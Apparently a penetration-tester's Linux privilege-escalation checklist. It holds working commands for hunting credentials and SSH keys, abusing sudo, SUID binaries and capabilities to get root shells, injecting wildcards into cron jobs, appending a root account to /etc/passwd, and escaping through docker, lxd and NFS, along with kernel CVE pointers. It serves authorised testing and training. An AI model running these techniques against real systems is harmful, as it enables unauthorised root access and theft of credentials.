# Linux privilege escalation — checklist in the order that pays

> **What is going on.** One sentence covers the whole page: *find something that runs as root and that you can influence* — the file it executes, a file it reads, its PATH or environment, or a bug in it. sudo rules, SUID binaries, capabilities, cron jobs and powerful groups are simply the places where root-level execution is handed out. Background: [00-concepts.md §4](00-concepts.md#4-linux-permission-model--why-each-privesc-works).

GTFOBins (`gtfobins.github.io`) is the lookup for every binary named below: search the binary, pick *sudo* / *SUID* / *capabilities*.

## 1. First two minutes

```bash
id; whoami; hostname; uname -a; cat /etc/os-release
sudo -l                                   # try with every password you have; also `sudo -V` (version)
cat /etc/passwd | grep -vE 'nologin|false'; ls -la /home /root 2>/dev/null
ss -tlnp 2>/dev/null || netstat -tlnp     # services on 127.0.0.1 = new attack surface → forward them (05-pivoting)
ps auxf;  ip a;  ip r;  cat /etc/hosts;  env
```

## 2. Loot before exploits

```bash
cat ~/.bash_history ~/.*_history ~/.viminfo 2>/dev/null
ls -la ~ ~/.ssh /home/*/.ssh 2>/dev/null;  find / -name 'id_*' -o -name '*.pem' -o -name '*.key' -o -name 'authorized_keys' 2>/dev/null
grep -rniE 'pass(word|wd)?\s*[=:]|secret|token|api_?key' /var/www /opt /srv /etc 2>/dev/null | grep -v Binary | head -50
find / \( -name '*.conf' -o -name '*.config' -o -name '*.ini' -o -name '.env' -o -name 'wp-config.php' -o -name 'settings.py' -o -name '*.kdbx' -o -name '*.sqlite*' -o -name '*.db' -o -name '*.bak' -o -name '*.old' \) -readable 2>/dev/null | grep -vE '^/(proc|sys|usr/(lib|share)|snap)' | head -60
ls -la /var/backups /var/mail /var/spool/mail /opt /srv /mnt /media /tmp /dev/shm 2>/dev/null
find / -newer /etc/hostname -type f 2>/dev/null | grep -vE '^/(proc|sys|run|dev|var/lib|usr)' | head -40     # files changed after install
```

DB creds in the web config → dump the users table → crack → `su`. Try every password on `su root`, `su <each user>`, `sudo -l`.

## 3. sudo

| `sudo -l` shows | Do |
|---|---|
| `(ALL) NOPASSWD: /usr/bin/<bin>` | GTFOBins → *sudo* (vim `:!sh`, less `!sh`, find `-exec`, awk, python, tar `--checkpoint-action`, git `-p help`, nmap, env, …) |
| a **script** you can edit, or that sits in a directory you can write | replace/rename it |
| a script calling commands **without full path** + `env_keep`/`SETENV` or no `secure_path` | `PATH=/tmp:$PATH sudo script` with your own binary |
| `env_keep+=LD_PRELOAD` | compile `void _init(){setuid(0);system("/bin/sh");}` as a shared object → `sudo LD_PRELOAD=/tmp/x.so <cmd>` |
| `env_keep+=PYTHONPATH` / `PERL5LIB` / `SETENV` with a python/perl script | module hijack: drop `os.py`-style module that the script imports |
| wildcard in the rule (`/bin/cat /var/log/*`) | path traversal `/var/log/../../root/.ssh/id_rsa`; extra arguments |
| `(user) NOPASSWD:` not root | `sudo -u user <cmd>` → lateral step |
| `(ALL, !root)` and sudo < 1.8.28 | `sudo -u#-1 <cmd>` (CVE-2019-14287) |
| sudo 1.8.2–1.9.5p1 | Baron Samedit CVE-2021-3156: `sudoedit -s '\'` + `` `perl -e 'print "A"x65536'` `` crashes = vulnerable |
| sudo 1.9.14–1.9.17 | `--chroot` bug CVE-2025-32463 (search the PoC) |
| `sudoedit` rule, sudo < 1.9.12p2 | CVE-2023-22809: `EDITOR='vim -- /etc/sudoers' sudoedit <allowed file>` |

## 4. SUID / SGID / capabilities

```bash
find / -perm -4000 -type f 2>/dev/null;  find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null
```

- Unknown / non-distro SUID binary = the intended path: `strings`, `ltrace`, `strace`, run it. Look for `system("cmd")` with a relative command (PATH hijack), a readable-file argument, a buffer overflow, a missing shared object (`strace 2>&1 | grep -i 'no such file'` → plant it).
- Standard binary with SUID that should not have it → GTFOBins *SUID* (`find . -exec /bin/sh -p \;`, `bash -p`, `cp`, `nano`, `systemctl`, `python`, `env`, `dd`, `base64` to read files).
- Capabilities: `cap_setuid` on python/perl/ruby → `python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'` · `cap_dac_read_search` → read any file (`tar`, custom reader) · `cap_dac_override` → write `/etc/passwd` · `cap_sys_admin`, `cap_sys_ptrace`, `cap_sys_module` → root with more work · `cap_net_raw` on tcpdump → sniff creds.
- `pkexec` SUID + polkit < 0.120 (Jan 2022) → PwnKit CVE-2021-4034.

## 5. Scheduled and running as root

```bash
cat /etc/crontab; ls -la /etc/cron.* /var/spool/cron/crontabs 2>/dev/null; crontab -l
systemctl list-timers --all 2>/dev/null; find /etc/systemd /lib/systemd -writable 2>/dev/null
./pspy64        # watch for UID=0 processes appearing; no pspy:
while :; do ps -eo user,cmd --sort=start_time | tail -5; sleep 1; done
```

- Writable script / writable directory in the chain / relative command inside it → put your payload: `cp /bin/bash /tmp/b; chmod 4755 /tmp/b` → `/tmp/b -p`.
- **Wildcard injection** in a root cron: `tar czf x *` → `touch -- '--checkpoint=1' '--checkpoint-action=exec=sh s.sh'` · `chown`/`chmod` `--reference=` · `rsync -e 'sh s.sh'` · `7z @file` (reads listed files into errors).
- Script imports a Python module from a writable path, or `PATH` in crontab starts with a writable dir.
- Writable `.service` / unit `ExecStart` binary → edit + wait for restart/reboot (can you `sudo systemctl restart`/reboot?).
- `logrotate` on a file you control (logrotten), `run-parts` over a writable dir, `/etc/update-motd.d/` writable → runs at SSH login.

## 6. Writable sensitive files

```bash
ls -la /etc/passwd /etc/shadow /etc/sudoers /etc/sudoers.d 2>/dev/null
find / -writable -type f 2>/dev/null | grep -vE '^/(proc|sys|dev|run|tmp|home|var/tmp)' | head -40
find / -writable -type d 2>/dev/null | grep -vE '^/(proc|sys|dev|run|tmp|var/tmp)' | head -40
```

- `/etc/passwd` writable: `echo "r00t:$(openssl passwd -1 pw):0:0::/root:/bin/bash" >> /etc/passwd` → `su r00t`.
- `/etc/shadow` readable → crack (hashcat 1800 for `$6$`, 7400 `$5$`, 500 `$1$`, 3200 `$2*$`); writable → replace root's hash.
- Writable dir early in root's `PATH`, writable `/etc/ld.so.conf.d`, writable library used by a root process.

## 7. Groups that are root

| Group | Abuse |
|---|---|
| `docker` | `docker run -v /:/mnt --rm -it alpine chroot /mnt sh` (any local image: `docker images`) |
| `lxd` / `lxc` | import an alpine image, `lxc init img c -c security.privileged=true`, `lxc config device add c d disk source=/ path=/mnt/root recursive=true`, start, `lxc exec c sh` |
| `disk` | `debugfs /dev/sda1` → `cat /root/.ssh/id_rsa`, `/etc/shadow` |
| `adm` | read `/var/log/*` → credentials in logs (auth, apache, app logs) |
| `shadow` | read `/etc/shadow` |
| `video` | screenshot the framebuffer `/dev/fb0` |
| `sudo` / `wheel` / `admin` | `sudo su` with the user's password |
| `staff` | write in `/usr/local/bin` (often first in root's PATH) |

## 8. Services, NFS, containers

- Internal service running as root (web app, MySQL, Redis, CUPS, a custom daemon on 127.0.0.1) → forward the port and exploit it like a remote one.
- MySQL as root + you have DB root creds → UDF (`lib_mysqludf_sys`) → command execution as root.
- **NFS** `no_root_squash` (`cat /etc/exports`): mount it on your machine as root, `cp /bin/bash . && chmod 4755 bash`, run `./bash -p` on the target.
- `screen`/`tmux` sessions of root you can attach (`tmux -S /path ls`, `screen -ls root/`), readable `/proc/<pid>/environ` or `cmdline` with secrets.
- Inside a container? (`/.dockerenv`, `cat /proc/1/cgroup`, hostname is a hex id) → look for: `/var/run/docker.sock` (`docker -H unix:///var/run/docker.sock run -v /:/mnt …`), `--privileged` (`mount /dev/sda1 /mnt`, cgroup `release_agent`), host mounts, `cap_sys_admin`, reused creds/keys for the host, the host's services at the gateway IP. Reference: [docker escape](../02-reference/codex-skills/docker-container-escape/SKILL.md).

## 9. Kernel and big-name CVEs (check versions early, use late)

| Bug | Affected (roughly) |
|---|---|
| Dirty COW CVE-2016-5195 | kernel < 4.8.3 (2016) |
| Dirty Pipe CVE-2022-0847 | 5.8 – 5.16.11 |
| PwnKit CVE-2021-4034 | polkit `pkexec` before Jan 2022 |
| Baron Samedit CVE-2021-3156 | sudo 1.8.2 – 1.9.5p1 |
| OverlayFS CVE-2021-3493 / GameOver(lay) CVE-2023-2640, CVE-2023-32629 | Ubuntu kernels |
| nf_tables CVE-2024-1086 | 5.14 – 6.6 |
| Looney Tunables CVE-2023-4911 | glibc 2.34 – 2.38 |
| Polkit CVE-2021-3560 | polkit 0.113 – 0.118 (dbus timing) |
| Netfilter / io_uring / others | search `linux kernel <version> privilege escalation` |

Version ranges are from memory: confirm with one search before spending time compiling. Compile on a matching distro/libc or statically (`gcc -static`).

## 10. Automation

`linpeas.sh` (read the red/yellow lines, then everything) · `pspy64` · `linux-exploit-suggester.sh` · `LinEnum.sh`.
Neither is installed here; get them onto the box via [02-shells-and-transfers.md](02-shells-and-transfers.md) §4.

Reference: [linux privesc skill](../02-reference/codex-skills/linux-privilege-escalation/SKILL.md) · [capabilities](../02-reference/codex-skills/linux-capabilities-privesc/SKILL.md) · [docker daemon](../02-reference/codex-skills/docker-daemon-privesc/SKILL.md).
